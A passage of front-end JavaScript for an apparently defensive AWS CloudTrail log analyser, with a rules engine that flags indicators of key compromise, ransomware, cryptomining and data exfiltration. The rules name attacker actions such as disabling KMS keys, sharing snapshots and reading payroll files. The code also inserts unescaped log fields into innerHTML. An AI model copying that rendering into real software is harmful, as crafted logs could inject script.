    pendingLogs = records;
    pendingFileName = fileName;

    // Update the ready panel
    document.getElementById("readyFileName").textContent = fileName;
    document.getElementById("readyEventCount").textContent = `${records.length} log event${records.length !== 1 ? 's' : ''} ready for analysis`;

    // Switch view: hide dropzone, show ready panel
    document.getElementById("dropzoneContainer").style.display = "none";
    document.getElementById("readyPanel").style.display = "block";

    // Hide scenario banner + dashboard until analysis runs
    document.getElementById("scenarioBannerContainer").style.display = "none";
    document.getElementById("dashboard").style.display = "none";
    document.getElementById("navRestartBtn").style.display = "none";

    lucide.createIcons();
}

// Reset everything back to the clean initial state
function resetToInitialState() {
    // Clear state
    logsData = [];
    pendingLogs = [];
    pendingFileName = "";

    const container = document.getElementById("threatScoresContainer");
    if (container) {
        container.innerHTML = "";
    }

    // BUG FIX: Destroy the Chart.js instance to prevent canvas reuse error on next load
    if (categoryChartInstance) {
        categoryChartInstance.destroy();
        categoryChartInstance = null;
    }

    // Reset the file input so the same file can be re-selected
    const fileInput = document.getElementById("jsonFile");
    fileInput.value = "";

    // Show dropzone + hero, hide ready panel and dashboard
    document.getElementById("dropzoneContainer").style.display = "block";
    document.getElementById("readyPanel").style.display = "none";
    document.getElementById("dashboard").style.display = "none";
    document.getElementById("heroBanner").style.display = "";
    document.getElementById("scenarioBannerContainer").style.display = "none";
    document.getElementById("navRestartBtn").style.display = "none";

    // Clear log table and alerts panel back to placeholder state
    document.getElementById("logTableBody").innerHTML = `<tr><td colspan="6" style="text-align: center; color: var(--text-secondary); padding: 50px 0;">Upload a CloudTrail log file above to begin analysis.</td></tr>`;
    document.getElementById("findings").innerHTML = `<div style="text-align: center; color: var(--text-secondary); padding: 50px 0; font-size:13px;">No threats evaluated yet.</div>`;

    // Scroll back to top
    window.scrollTo({ top: 0, behavior: "smooth" });
}

// Safe name resolver helper
function getIdentityName(log) {
    if (!log || typeof log !== 'object') return "unknown";
    if (!log.userIdentity || typeof log.userIdentity !== 'object') return "unknown";
    
    // Check direct user name
    if (log.userIdentity.userName) {
        return String(log.userIdentity.userName);
    }
    // Check assumed role context sessions
    if (log.userIdentity.sessionContext && typeof log.userIdentity.sessionContext === 'object') {
        const sessionIssuer = log.userIdentity.sessionContext.sessionIssuer;
        if (sessionIssuer && typeof sessionIssuer === 'object') {
            return String(sessionIssuer.userName || "assumed-role");
        }
    }
    return String(log.userIdentity.type || "unknown-identity");
}

function populateDashboard(logsList, fileName = "") {
    logsData = [...logsList].sort((a, b) => {
        const timeA = a && a.eventTime ? new Date(a.eventTime).getTime() : 0;
        const timeB = b && b.eventTime ? new Date(b.eventTime).getTime() : 0;
        return (isNaN(timeA) ? 0 : timeA) - (isNaN(timeB) ? 0 : timeB);
    });
    
    // 1. Refresh Stats cards
    updateSummaryStats();
    
    // 2. Compute threat engine check
    const threatReport = evaluateSecurityPolicies(logsData);
    
    // 3. Render assessment visuals
    drawRiskScoreGauges(logsData, fileName);
    drawLogsTable(logsData);
    drawThreatsReport(threatReport.alerts);
    drawTimelineFeed(logsData);
    drawPrintReportLayout(threatReport.alerts, threatReport.finalRiskScore);
    drawAnalyticsChart(logsData);

    // 4. New feature renderers
    drawActivityHeatmap(logsData);
    drawIpAnalysisTable(logsData);
    drawUserProfilerCards(logsData);
    updatePillBadges(logsData);

    // 5. Update Scenario Banner
    updateScenarioBanner(threatReport, fileName);

    // 6. Show analysis toast
    showAnalysisToast(threatReport);

    // Refactor icons
    lucide.createIcons();
}

// Update Scenario Banner dynamically based on the uploaded file contents
function updateScenarioBanner(threatReport, fileName) {
    const bannerContainer = document.getElementById("scenarioBannerContainer");
    const banner = document.getElementById("activeScenarioBanner");
    const icon = document.getElementById("scenarioIcon");
    const title = document.getElementById("scenarioTitle");
    const fileText = document.getElementById("scenarioFile");
    const badge = document.getElementById("scenarioBadge");
    
    if (!bannerContainer || !logsData || logsData.length === 0) {
        if (bannerContainer) bannerContainer.style.display = "none";
        return;
    }
    
    bannerContainer.style.display = "block";
    fileText.innerText = `Source File: ${fileName || "unknown_file.json"}`;
    
    // Reset classes
    banner.className = "alert-item";
    badge.className = "status-badge";
    
    const hasIncident = threatReport.alerts.some(a => a.severity === "High" || a.severity === "Critical");
    const filenameLower = (fileName || "").toLowerCase();
    
    if (hasIncident) {
        banner.classList.add("severity-Critical");
        icon.setAttribute("data-lucide", "shield-alert");
        icon.style.color = "var(--danger)";
        
        if (filenameLower.includes("attack") || filenameLower.includes("cloudtrail_log") || filenameLower.includes("compromise")) {
            title.innerText = "Simulated Incident Scenario: Access Key Compromise & S3 Data Deletion";
        } else if (filenameLower.includes("ransomware") || filenameLower.includes("ransom")) {
            title.innerText = "Simulated Incident Scenario: Ransomware Attack & KMS Key Disabling";
        } else if (filenameLower.includes("insider")) {
            title.innerText = "Simulated Incident Scenario: Insider Threat & Sensitive Data Exfiltration";
        } else if (filenameLower.includes("cryptomining") || filenameLower.includes("crypto")) {
            title.innerText = "Simulated Incident Scenario: Unauthorized Cryptomining Campaign";
        } else {
            title.innerText = "Active Forensics: AWS CloudTrail Threats Detected";
        }
        
        badge.innerText = "Threats Detected";
        badge.className = "status-badge status-badge-danger";
    } else if (threatReport.alerts.length > 0) {
        banner.classList.add("severity-Medium");
        icon.setAttribute("data-lucide", "alert-triangle");
        icon.style.color = "var(--warning)";
        
        if (filenameLower.includes("insider")) {
            title.innerText = "Simulated Incident Scenario: Insider Threat (Suspicious Activity)";
        } else {
            title.innerText = "Active Forensics: Suspicious Events Detected (Medium Risk)";
        }
        badge.innerText = "Suspicious";
        badge.className = "status-badge status-badge-warning";
    } else {
        banner.classList.add("severity-Success");
        icon.setAttribute("data-lucide", "shield-check");
        icon.style.color = "var(--success)";
        
        if (filenameLower.includes("normal") || logsData.some(l => getIdentityName(l) === "alice-dev")) {
            title.innerText = "Standard Incident Scenario: Normal Cloud Developer Operations";
        } else {
            title.innerText = "Active Forensics: Clean CloudTrail Log File (No Threat Signatures)";
        }
        
        badge.innerText = "Clean Logs";
        badge.className = "status-badge status-badge-success";
    }
}

// Update stats numbers
function updateSummaryStats() {
    const totalCount = logsData.length;
    const distinctUsers = new Set(logsData.map(l => getIdentityName(l))).size;
    const uniqueIps = new Set(logsData.map(l => l.sourceIPAddress || "unknown").filter(ip => ip !== "unknown")).size;
    
    const highRiskActionsCount = logsData.filter(l => criticalApisList.includes(l.eventName)).length;
    // FIX: Count both errorCode-based failures AND ConsoleLogin response failures
    const authenticationFailuresCount = logsData.filter(l => {
        const hasErrCode = l.errorCode === "AccessDenied" || l.errorCode === "UnauthorizedOperation";
        const hasLoginFail = l.eventName === "ConsoleLogin" &&
            l.responseElements && l.responseElements.ConsoleLogin === "Failure";
        return hasErrCode || hasLoginFail;
    }).length;

    // Animated count-up for premium feel
    function animateCount(elId, target, duration = 700) {
        const el = document.getElementById(elId);
        if (!el) return;
        const start = 0;
        const startTime = performance.now();
        function step(now) {
            const elapsed = now - startTime;
            const progress = Math.min(elapsed / duration, 1);
            // Ease-out cubic
            const eased = 1 - Math.pow(1 - progress, 3);
            el.innerText = Math.round(start + (target - start) * eased);
            if (progress < 1) requestAnimationFrame(step);
        }
        requestAnimationFrame(step);
    }

    animateCount("totalEvents", totalCount);
    animateCount("totalUsers", distinctUsers);
    animateCount("highRisk", highRiskActionsCount);
    animateCount("failedEvents", authenticationFailuresCount);
}

// Security Threat Rules Engine (Beginner friendly comments)
function evaluateSecurityPolicies(logs) {
    let alerts = [];
    let riskPoints = 0;
    
    // Tracking indicators
    let accessDeniedByIP = {};
    let rootLoginsList = [];
    let consoleLoginsNoMfa = [];
    let credentialManipulations = [];
    let deletedResourcesList = [];
    let kmsManipulations = [];
    let snapshotSharing = [];
    let cryptoInstances = [];
    let cryptoPorts = [];
    let publicBucketChanges = [];
    let sensitiveS3Reads = [];

    logs.forEach(log => {
        const callerIdentity = getIdentityName(log);
        const apiCalled = log.eventName;
        const originIp = log.sourceIPAddress || "unknown";
        // FIX: Also treat ConsoleLogin response "Failure" as an auth failure
        const hasErrCodeFail = log.errorCode === "AccessDenied" || log.errorCode === "UnauthorizedOperation";
        const hasLoginFail = apiCalled === "ConsoleLogin" &&
            log.responseElements && log.responseElements.ConsoleLogin === "Failure";
        const hasAuthFailed = hasErrCodeFail || hasLoginFail;
        
        // 1. Keep track of Access Denied codes to spot bruteforce behavior
        if (hasAuthFailed) {
            accessDeniedByIP[originIp] = (accessDeniedByIP[originIp] || 0) + 1;
        }

        // 2. Identify if root credentials are used directly
        if (log.userIdentity && log.userIdentity.type === "Root") {
            rootLoginsList.push(log);
        }

        // 3. Check if Console Login is done without MFA protection
        if (apiCalled === "ConsoleLogin") {
            const isMfaActive = log.additionalEventData && log.additionalEventData.MFAUsed;
            if (isMfaActive === "No") {
                consoleLoginsNoMfa.push(log);
            }
        }

        // 4. Spot privilege creations or access keys modifications
        if (["CreateAccessKey", "CreateUser", "AttachUserPolicy", "AttachGroupPolicy", "AttachRolePolicy", "PutUserPolicy"].includes(apiCalled)) {
            credentialManipulations.push(log);
        }

        // 5. Detect data deletion or trail logging stops
        if (["DeleteBucket", "DeleteBucketPolicy", "DeleteUser", "DeleteGroup", "DeleteRole", "DeleteTrail", "StopLogging"].includes(apiCalled)) {
            deletedResourcesList.push(log);
        }

        // 6. Detect KMS key disabling/deletion (Ransomware)
        if (["DisableKey", "ScheduleKeyDeletion"].includes(apiCalled)) {
            kmsManipulations.push(log);
        }

        // 7. Detect snapshot sharing changes (Ransomware/Data Exfiltration)
        if (apiCalled === "ModifySnapshotAttribute") {
            const req = log.requestParameters;
            if (req && req.createVolumePermission && req.createVolumePermission.add) {
                snapshotSharing.push(log);
            }
        }

        // 8. Detect large compute resource runs (Cryptomining)
        if (apiCalled === "RunInstances") {
            const req = log.requestParameters;
            if (req && req.instanceType && (req.instanceType.startsWith("p") || req.instanceType.startsWith("g"))) {
                cryptoInstances.push(log);
            }
        }

        // 9. Detect cryptomining network ports (Cryptomining)
        if (apiCalled === "AuthorizeSecurityGroupIngress") {
            const req = log.requestParameters;
            if (req && req.ipPermissions) {
                const perms = req.ipPermissions;
                if (perms.fromPort === 3333 || perms.toPort === 3333) {
                    cryptoPorts.push(log);
                }
            }
        }

        // 10. Detect public sharing of S3 buckets (Insider Threat/Data Exfiltration)
        if (apiCalled === "PutBucketAcl") {
            const req = log.requestParameters;
            if (req && req.AccessControlPolicy && req.AccessControlPolicy.Grant) {
                const grant = req.AccessControlPolicy.Grant;
                if (JSON.stringify(grant).includes("AllUsers")) {
                    publicBucketChanges.push(log);
                }
            }
        }

        // 11. Detect access to sensitive corporate files (Insider Threat/Data Exfiltration)
        if (apiCalled === "GetObject") {
            const req = log.requestParameters;
            if (req && req.key) {
                const keyLower = req.key.toLowerCase();
                if (keyLower.includes("salary") || keyLower.includes("payroll") || keyLower.includes("merger") || keyLower.includes("confidential")) {
                    sensitiveS3Reads.push(log);
                }
            }
        }
    });

    // Rule 1: Multi-Factor Authentication Check
    if (activeThreatRules.some(r => r.id === "rule_1") && consoleLoginsNoMfa.length > 0) {
        const ruleData = activeThreatRules.find(r => r.id === "rule_1");
        alerts.push({
            severity: ruleData.severity,
            category: ruleData.category,
            title: ruleData.title,
            points: ruleData.points,
            description: ruleData.description || `Detected ${consoleLoginsNoMfa.length} user console login(s) with MFA disabled. Compromised passwords can grant direct console entry without this safety check.`,
            mitigation: ruleData.mitigation || "Create a Service Control Policy (SCP) to deny console access without MFA, and immediately enable MFA for the users.",
            details: consoleLoginsNoMfa.map(l => `User <b>${getIdentityName(l)}</b> from IP <b>${l.sourceIPAddress}</b> at ${l.eventTime}`).join("<br>")
        });
        riskPoints += ruleData.points;
    }

    // Rule 2: Root account operations
    if (activeThreatRules.some(r => r.id === "rule_2") && rootLoginsList.length > 0) {
        const ruleData = activeThreatRules.find(r => r.id === "rule_2");
        alerts.push({
            severity: ruleData.severity,
            category: ruleData.category,
            title: ruleData.title,
            points: ruleData.points,
            description: ruleData.description || `Detected ${rootLoginsList.length} action(s) performed by the Root User. AWS warns against using Root credentials for daily operations.`,
            mitigation: ruleData.mitigation || "Lock Root credentials away in a secure vault. Create IAM Administrators or use AWS IAM Identity Center for operations.",
            details: rootLoginsList.map(l => `Event <b>${l.eventName}</b> in region <b>${l.awsRegion}</b> at ${l.eventTime}`).join("<br>")
        });
        riskPoints += ruleData.points;
    }

    // Rule 3: API Bruteforce scanning patterns
    if (activeThreatRules.some(r => r.id === "rule_3")) {
        const ruleData = activeThreatRules.find(r => r.id === "rule_3");
        Object.entries(accessDeniedByIP).forEach(([ip, failureCount]) => {
            if (failureCount >= 3) {
                alerts.push({
                    severity: ruleData.severity,
                    category: ruleData.category,
                    title: ruleData.title,
                    points: ruleData.points,
                    description: ruleData.description || `IP address ${ip} triggered ${failureCount} Access Denied errors. This signature suggests a credential sweep or automated privilege scanning.`,
                    mitigation: ruleData.mitigation || "Temporarily block the source IP on NACLs or Security Groups. Audit the API key credentials associated with the failure.",
                    details: `Origin IP address <b>${ip}</b> triggered multiple AWS permission blocks.`
                });
                riskPoints += ruleData.points;
            }
        });
    }

    // Rule 4: Credential adjustments (Persistence)
    if (activeThreatRules.some(r => r.id === "rule_4") && credentialManipulations.length > 0) {
        const ruleData = activeThreatRules.find(r => r.id === "rule_4");
        alerts.push({
            severity: ruleData.severity,
            category: ruleData.category,
            title: ruleData.title,
            points: ruleData.points,
            description: ruleData.description || `Detected IAM credential creations or admin attachments (${credentialManipulations.length} events). Attackers do this to maintain access.`,
            mitigation: ruleData.mitigation || "Verify if these credential alterations were authorized. Immediately delete any unmapped access keys using `DeleteAccessKey`.",
            details: credentialManipulations.map(l => `Caller <b>${getIdentityName(l)}</b> ran API <b>${l.eventName}</b> at ${l.eventTime}`).join("<br>")
        });
        riskPoints += ruleData.points;
    }

    // Rule 5: Resource deletion or log logging stop
    if (activeThreatRules.some(r => r.id === "rule_5") && deletedResourcesList.length > 0) {
        const ruleData = activeThreatRules.find(r => r.id === "rule_5");
        alerts.push({
            severity: ruleData.severity,
            category: ruleData.category,
            title: ruleData.title,
            points: ruleData.points,
            description: ruleData.description || `Detected deletion of S3 data stores, policies, users, or CloudTrail logging configurations.`,
            mitigation: ruleData.mitigation || "Check S3 backup archives. Restrict administrative user deletions by implementing multi-user authorization policies.",
            details: deletedResourcesList.map(l => `Caller <b>${getIdentityName(l)}</b> executed API <b>${l.eventName}</b> at ${l.eventTime}`).join("<br>")
        });
        riskPoints += ruleData.points;
    }

    // Rule 6: Ransomware Indicator — KMS Key disabling or sharing of snapshots externally
    if (activeThreatRules.some(r => r.id === "rule_6") && (kmsManipulations.length > 0 || snapshotSharing.length > 0)) {
        const ruleData = activeThreatRules.find(r => r.id === "rule_6");
        let detailsList = [];
        if (kmsManipulations.length > 0) {
            detailsList.push(...kmsManipulations.map(l => `KMS Key alteration: API <b>${l.eventName}</b> on key <b>${l.requestParameters ? (l.requestParameters.keyId || 'unknown') : 'unknown'}</b> by <b>${getIdentityName(l)}</b> at ${l.eventTime}`));
        }
        if (snapshotSharing.length > 0) {
            detailsList.push(...snapshotSharing.map(l => `EBS Snapshot shared: API <b>${l.eventName}</b> on snapshot <b>${l.requestParameters ? (l.requestParameters.snapshotId || 'unknown') : 'unknown'}</b> (shared with AWS ID <b>${l.requestParameters?.createVolumePermission?.add?.userId || 'unknown'}</b>) at ${l.eventTime}`));
        }
        alerts.push({
            severity: ruleData.severity,
            category: ruleData.category,
            title: ruleData.title,
            points: ruleData.points,
            description: ruleData.description || `Detected unauthorized KMS key modifications or EBS snapshot exfiltration attempts. Ransomware attackers disable encryption keys to lock access and share snapshots externally to steal data.`,
            mitigation: ruleData.mitigation || "Immediately enable/restore the affected KMS key. Remove the external account permissions from the EBS snapshot. Revoke the calling IAM credentials.",
            details: detailsList.join("<br>")
        });
        riskPoints += ruleData.points;
    }

    // Rule 7: Cryptomining / Resource Abuse Indicator
    if (activeThreatRules.some(r => r.id === "rule_7") && (cryptoInstances.length > 0 || cryptoPorts.length > 0)) {
        const ruleData = activeThreatRules.find(r => r.id === "rule_7");
        let detailsList = [];
        if (cryptoInstances.length > 0) {
            detailsList.push(...cryptoInstances.map(l => `Compute run request: <b>${l.eventName}</b> for instance type <b>${l.requestParameters ? (l.requestParameters.instanceType || 'unknown') : 'unknown'}</b> (qty: <b>${l.requestParameters ? (l.requestParameters.maxCount || 1) : 1}</b>) at ${l.eventTime}`));
        }
        if (cryptoPorts.length > 0) {
            detailsList.push(...cryptoPorts.map(l => `Network security policy change: API <b>${l.eventName}</b> opening port <b>3333</b> to all IPs at ${l.eventTime}`));
        }
        alerts.push({
            severity: ruleData.severity,
            category: ruleData.category,
            title: ruleData.title,
            points: ruleData.points,
            description: ruleData.description || `Detected launch requests for expensive GPU/CPU instances or incoming rules opening port 3333 (common cryptomining pool traffic).`,
            mitigation: ruleData.mitigation || "Terminate unauthorized EC2 instances. Revoke the inbound security group rule. Restrict IAM permissions to launch high-performance instance types.",
            details: detailsList.join("<br>")
        });
        riskPoints += ruleData.points;
    }

    // Rule 8: S3 Data Exfiltration & Public Bucket Sharing Indicator (Insider Threat)
    if (activeThreatRules.some(r => r.id === "rule_8") && (publicBucketChanges.length > 0 || sensitiveS3Reads.length > 0)) {
        const ruleData = activeThreatRules.find(r => r.id === "rule_8");
        let detailsList = [];
        if (publicBucketChanges.length > 0) {
            detailsList.push(...publicBucketChanges.map(l => `Bucket ACL made public: API <b>${l.eventName}</b> on bucket <b>${l.requestParameters ? (l.requestParameters.bucketName || 'unknown') : 'unknown'}</b> at ${l.eventTime}`));
        }
        if (sensitiveS3Reads.length > 0) {
            detailsList.push(...sensitiveS3Reads.map(l => `Sensitive file read: API <b>${l.eventName}</b> on file <b>${l.requestParameters ? (l.requestParameters.key || 'unknown') : 'unknown'}</b> in bucket <b>${l.requestParameters ? (l.requestParameters.bucketName || 'unknown') : 'unknown'}</b> at ${l.eventTime}`));
        }
        alerts.push({
            severity: ruleData.severity,
            category: ruleData.category,
            title: ruleData.title,
            points: ruleData.points,
            description: ruleData.description || `Detected actions attempting to modify S3 buckets to be public (anonymous access) or sequential downloads of sensitive business documents.`,
            mitigation: ruleData.mitigation || "Immediately revert bucket ACLs to private. Block access keys/identities downloading unauthorized data. Enable AWS S3 Block Public Access.",
            details: detailsList.join("<br>")
        });
        riskPoints += ruleData.points;
    }

    // Evaluate Custom Threat Detection Rules
    activeThreatRules.forEach(rule => {
        if (!rule.id.startsWith("custom_")) return; // Only process custom rules here
        
        let triggeredLogs = [];
        if (rule.type === "custom_event_name") {
            triggeredLogs = logs.filter(l => l.eventName === rule.value);
        } else if (rule.type === "custom_access_denied") {
            triggeredLogs = logs.filter(l => l.errorCode === "AccessDenied" || l.errorCode === "Client.UnauthorizedOperation");
        } else if (rule.type === "custom_identity") {
            triggeredLogs = logs.filter(l => getIdentityName(l).toLowerCase().includes(rule.value.toLowerCase()));
        } else if (rule.type === "custom_source_ip") {
            triggeredLogs = logs.filter(l => l.sourceIPAddress === rule.value);
        }
        
        if (triggeredLogs.length > 0) {
            alerts.push({
                severity: rule.severity,
                category: rule.category,
                title: rule.title,
                points: rule.points,
                description: rule.description || `Custom rule triggered by logs matching '${rule.value}'.`,
                mitigation: rule.mitigation || "Review matching timeline events and restrict permissions for calling IAM keys.",
                details: triggeredLogs.slice(0, 5).map(l => `API <b>${l.eventName}</b> by <b>${getIdentityName(l)}</b> from <b>${l.sourceIPAddress}</b> at ${l.eventTime}`).join("<br>") + (triggeredLogs.length > 5 ? `<br>+${triggeredLogs.length - 5} more events.` : "")
            });
            riskPoints += rule.points;
        }
    });

    // Max risk bound at 100%
    const finalRiskScore = Math.min(riskPoints, 100);
    return { alerts, finalRiskScore, riskPoints };
}

// Animate risk scorecard progress bar
// Generate single Threat Score card DOM node
function drawThreatScoreCard(threatReport, fileName, index) {
    const value = threatReport.finalRiskScore;   // always capped at 100
    const rawPoints = threatReport.riskPoints;    // uncapped real sum (for scaling)
    const alerts = threatReport.alerts;

    // Determine badge classes and colors
    let badgeText, badgeClass, strokeColor, scoreColor;
    if (value >= 75) {
        badgeText = "CRITICAL";
        badgeClass = "status-badge-danger";
        strokeColor = "var(--danger)";
        scoreColor = "var(--danger)";
    } else if (value >= 40) {
        badgeText = "HIGH";
        badgeClass = "status-badge-warning";
        strokeColor = "var(--warning)";
        scoreColor = "var(--warning)";
    } else if (value > 0) {
        badgeText = "MEDIUM";
        badgeClass = "status-badge-info";
        strokeColor = "var(--primary)";
        scoreColor = "var(--primary)";
    } else {
        badgeText = "LOW";
        badgeClass = "status-badge-success";
        strokeColor = "var(--success)";
        scoreColor = "var(--success)";
    }

    const card = document.createElement("div");
    card.className = "dashboard-card";
    card.style.flex = "1 1 360px";
    card.style.minWidth = "320px";

    // Scale each alert's displayed points proportionally so they always sum to <= finalRiskScore (max 100).
    // Formula: scaledPoints = floor(rule.points / rawPoints * 100)
    // Remainder distributed to the highest-weight alert to avoid showing wrong total.
    const scaleFactor = rawPoints > 100 ? (100 / rawPoints) : 1;

    let scaledAlerts = alerts.map(alert => ({
        ...alert,
        scaledPoints: Math.floor((alert.points || 0) * scaleFactor)
    }));

    // Correct rounding drift so displayed values sum exactly to value (finalRiskScore)
    const scaledSum = scaledAlerts.reduce((s, a) => s + a.scaledPoints, 0);
    const remainder = value - scaledSum;
    if (remainder > 0 && scaledAlerts.length > 0) {
        const maxIdx = scaledAlerts.reduce((best, a, i) =>
            a.points > scaledAlerts[best].points ? i : best, 0);
        scaledAlerts[maxIdx].scaledPoints += remainder;
    }

    // Generate breakdown items HTML using scaled points
    let breakdownHtml = "";
    if (scaledAlerts.length === 0) {
        breakdownHtml = `<div style="text-align: center; color: var(--text-secondary); padding: 20px 0; font-size: 11px;">No active threats detected.</div>`;
    } else {
        scaledAlerts.forEach(alert => {
            const pts = alert.scaledPoints;
            let severityColor = "var(--info)";
            if (alert.severity === "Critical" || alert.severity === "High") severityColor = "var(--danger)";
            else if (alert.severity === "Medium") severityColor = "var(--warning)";

            breakdownHtml += `
                <div style="display: flex; justify-content: space-between; align-items: center; padding: 6px 8px; background: var(--bg-app); border-left: 3px solid ${severityColor}; border-radius: 4px; font-size: 11px;">
                    <span style="font-weight: 600; color: var(--text-primary); text-overflow: ellipsis; overflow: hidden; white-space: nowrap; max-width: 170px;" title="${alert.title}">${alert.title}</span>
                    <span style="font-weight: 700; color: ${severityColor}; font-family: 'Space Grotesk', sans-serif; flex-shrink: 0;">+${pts} pts</span>
                </div>
            `;
        });
    }

    // HTML structure for card
    card.innerHTML = `
        <div class="card-header-bar">
            <h2>
                <i data-lucide="gauge" style="color: var(--primary); width:16px; height:16px;"></i>
                Threat Score: <span style="font-weight: 500; font-size: 13px; color: var(--text-secondary);">${fileName}</span>
            </h2>
            <span class="status-badge ${badgeClass}">${badgeText}</span>
        </div>
        <div class="threat-card-body" style="display: flex; align-items: center; justify-content: space-around; width: 100%; gap: 16px; flex-wrap: wrap; margin-top: 8px;">
            <div class="linear-gauge-area" style="flex: 1.2; min-width: 200px; display: flex; flex-direction: column; gap: 8px; padding: 4px 0;">
                <div style="display: flex; justify-content: space-between; align-items: baseline; line-height: 1;">
                    <span style="font-size: 28px; font-weight: 800; font-family: 'Space Grotesk', sans-serif; color: ${scoreColor};">${value}</span>
                    <span style="font-size: 9px; color: var(--text-secondary); font-weight: 700; text-transform: uppercase; letter-spacing: 0.05em;">out of 100</span>
                </div>

                <!-- Horizontal status track -->
                <div style="position: relative; width: 100%; height: 8px; border-radius: 99px; margin: 12px 0 6px; overflow: visible; background-image: linear-gradient(to right, var(--success) 0%, var(--primary) 30%, var(--warning) 60%, var(--danger) 100%); opacity: 0.85;">
                    <div style="position: absolute; left: ${value}%; top: -5px; width: 18px; height: 18px; border-radius: 50%; background: ${scoreColor}; border: 3px solid var(--bg-card); transform: translateX(-50%); box-shadow: 0 2px 5px rgba(0,0,0,0.25); z-index: 10; transition: left 1s cubic-bezier(0.34,1.12,0.64,1);"></div>
                </div>

                <!-- Colored legend scale labels underneath -->
                <div style="display: flex; justify-content: space-between; font-size: 7.5px; font-weight: 800; color: var(--text-secondary); text-transform: uppercase; border-top: 1px solid var(--border-color); padding-top: 6px; margin-top: 2px;">
                    <div style="display: flex; flex-direction: column; align-items: flex-start;">
                        <span style="color: var(--success);">Low</span>
                        <span style="font-family:'Space Grotesk',sans-serif; font-size: 8px; color: var(--text-secondary);">0</span>
                    </div>
                    <div style="display: flex; flex-direction: column; align-items: center;">
                        <span style="color: var(--primary);">Medium</span>
                        <span style="font-family:'Space Grotesk',sans-serif; font-size: 8px; color: var(--text-secondary);">1-39</span>
                    </div>
                    <div style="display: flex; flex-direction: column; align-items: center;">
                        <span style="color: var(--warning);">High</span>
                        <span style="font-family:'Space Grotesk',sans-serif; font-size: 8px; color: var(--text-secondary);">40-74</span>
                    </div>
                    <div style="display: flex; flex-direction: column; align-items: flex-end;">
                        <span style="color: var(--danger);">Critical</span>
                        <span style="font-family:'Space Grotesk',sans-serif; font-size: 8px; color: var(--text-secondary);">75-100</span>
                    </div>
                </div>
            </div>
            <div class="threat-breakdown" style="flex: 1.5; min-width: 200px; font-size: 11.5px; color: var(--text-secondary); max-height: 150px; overflow-y: auto; padding-right: 4px;">
                <div style="font-weight: 700; color: var(--text-primary); margin-bottom: 8px; font-size: 12.5px; display: flex; justify-content: space-between; align-items: center; border-bottom: 1px solid var(--border-color); padding-bottom: 6px;">
                    <span>Forensic Threat Breakdown</span>
                    <span style="font-size: 11px; font-weight: 800; color: var(--text-secondary); background: var(--bg-app); padding: 2px 6px; border-radius: 99px;">${value} / 100</span>
                </div>
                <div style="display: flex; flex-direction: column; gap: 6px;">
                    ${breakdownHtml}
                </div>
            </div>
        </div>
    `;

    return card;
}

// Generate threat score cards for all analyzed files
function drawRiskScoreGauges(logsList, fileName) {
    const container = document.getElementById("threatScoresContainer");
    if (!container) return;
    container.innerHTML = "";

    // Group logs by file source
    const logsByFile = {};
    logsList.forEach(log => {
        const sourceFile = log._fileSource || fileName || "Unknown File";
        if (!logsByFile[sourceFile]) {
            logsByFile[sourceFile] = [];
        }
        logsByFile[sourceFile].push(log);
    });

    const fileNames = Object.keys(logsByFile);
    fileNames.forEach((fileKey, idx) => {
        const fileLogs = logsByFile[fileKey];
        const threatReport = evaluateSecurityPolicies(fileLogs);
        const card = drawThreatScoreCard(threatReport, fileKey, idx);
        container.appendChild(card);
    });

    lucide.createIcons();
}

// Populate explorer data grid table
function drawLogsTable(logsList) {
    const tbody = document.getElementById("logTableBody");
    tbody.innerHTML = "";

    if (logsList.length === 0) {
        tbody.innerHTML = `<tr><td colspan="6" style="text-align: center; color: var(--text-secondary); padding: 40px 0;">No matching records found.</td></tr>`;
        return;
    }

    logsList.forEach(log => {
        const row = document.createElement("tr");
        row.addEventListener("click", () => showEventDetails(log));

        // FIX: Also detect ConsoleLogin failures in table badge rendering
        const isAuthFailed = log.errorCode === "AccessDenied" || log.errorCode === "UnauthorizedOperation" ||
            (log.eventName === "ConsoleLogin" && log.responseElements && log.responseElements.ConsoleLogin === "Failure");
        const isCriticalCalled = criticalApisList.includes(log.eventName);

        let badge = `<span class="status-badge status-badge-success">Success</span>`;
        if (isAuthFailed) {
            badge = `<span class="status-badge status-badge-danger">Blocked</span>`;
        } else if (isCriticalCalled) {
            badge = `<span class="status-badge status-badge-warning">Risk Action</span>`;
        }

        row.innerHTML = `
            <td>${formatDateString(log.eventTime)}</td>
            <td><span style="font-weight: 500;">${getIdentityName(log)}</span></td>
            <td><code style="color: var(--primary); font-weight: 600;">${log.eventName}</code></td>
            <td>${log.sourceIPAddress || "N/A"}</td>
            <td><span style="font-family: 'JetBrains Mono', monospace; font-size: 11px;">${log.awsRegion}</span></td>
            <td>${badge}</td>
        `;
        tbody.appendChild(row);
    });
}

// Handle inputs and search pill filters
function runLogSearchFilter() {
    const textQuery = document.getElementById("search").value.toLowerCase();
    const activePillType = document.querySelector(".filter-pill.active").dataset.filter;

    const filteredSet = logsData.filter(log => {
        const userName = getIdentityName(log).toLowerCase();
        const apiName = log.eventName.toLowerCase();
        const sourceIp = (log.sourceIPAddress || "").toLowerCase();
        const area = (log.awsRegion || "").toLowerCase();
        
        const matchesQuery = userName.includes(textQuery) || 
                             apiName.includes(textQuery) || 
                             sourceIp.includes(textQuery) || 
                             area.includes(textQuery);

        if (!matchesQuery) return false;

        // Apply filters depending on pill selected
        if (activePillType === "all") return true;
        if (activePillType === "iam") {
            const src = (log.eventSource || "").toLowerCase();
            return src.includes("iam") || apiName.includes("accesskey") || apiName.includes("policy");
        }
        if (activePillType === "s3") {
            const src = (log.eventSource || "").toLowerCase();
            return src.includes("s3") || apiName.includes("bucket");
        }
        if (activePillType === "failures") {
            // BUG FIX: also count ConsoleLogin response failures, not just errorCode failures
            const hasErrCode = log.errorCode === "AccessDenied" || log.errorCode === "UnauthorizedOperation";
            const hasLoginFail = log.eventName === "ConsoleLogin" &&
                log.responseElements && log.responseElements.ConsoleLogin === "Failure";
            return hasErrCode || hasLoginFail;
        }
        if (activePillType === "root") {
            return log.userIdentity && log.userIdentity.type === "Root";
        }
        
        return true;
    });

    drawLogsTable(filteredSet);
}

// Update pill button count badges
function updatePillBadges(logs) {
    const counts = {
        all: logs.length,
        iam: logs.filter(l => {
            const src = (l.eventSource || "").toLowerCase();
            const name = (l.eventName || "").toLowerCase();
            return src.includes("iam") || name.includes("accesskey") || name.includes("policy");
        }).length,
        s3: logs.filter(l => {
            const src = (l.eventSource || "").toLowerCase();
            const name = (l.eventName || "").toLowerCase();
            return src.includes("s3") || name.includes("bucket");
        }).length,
        // BUG FIX: match the same failure definition as the filter and table (include ConsoleLogin failures)
        failures: logs.filter(l => {
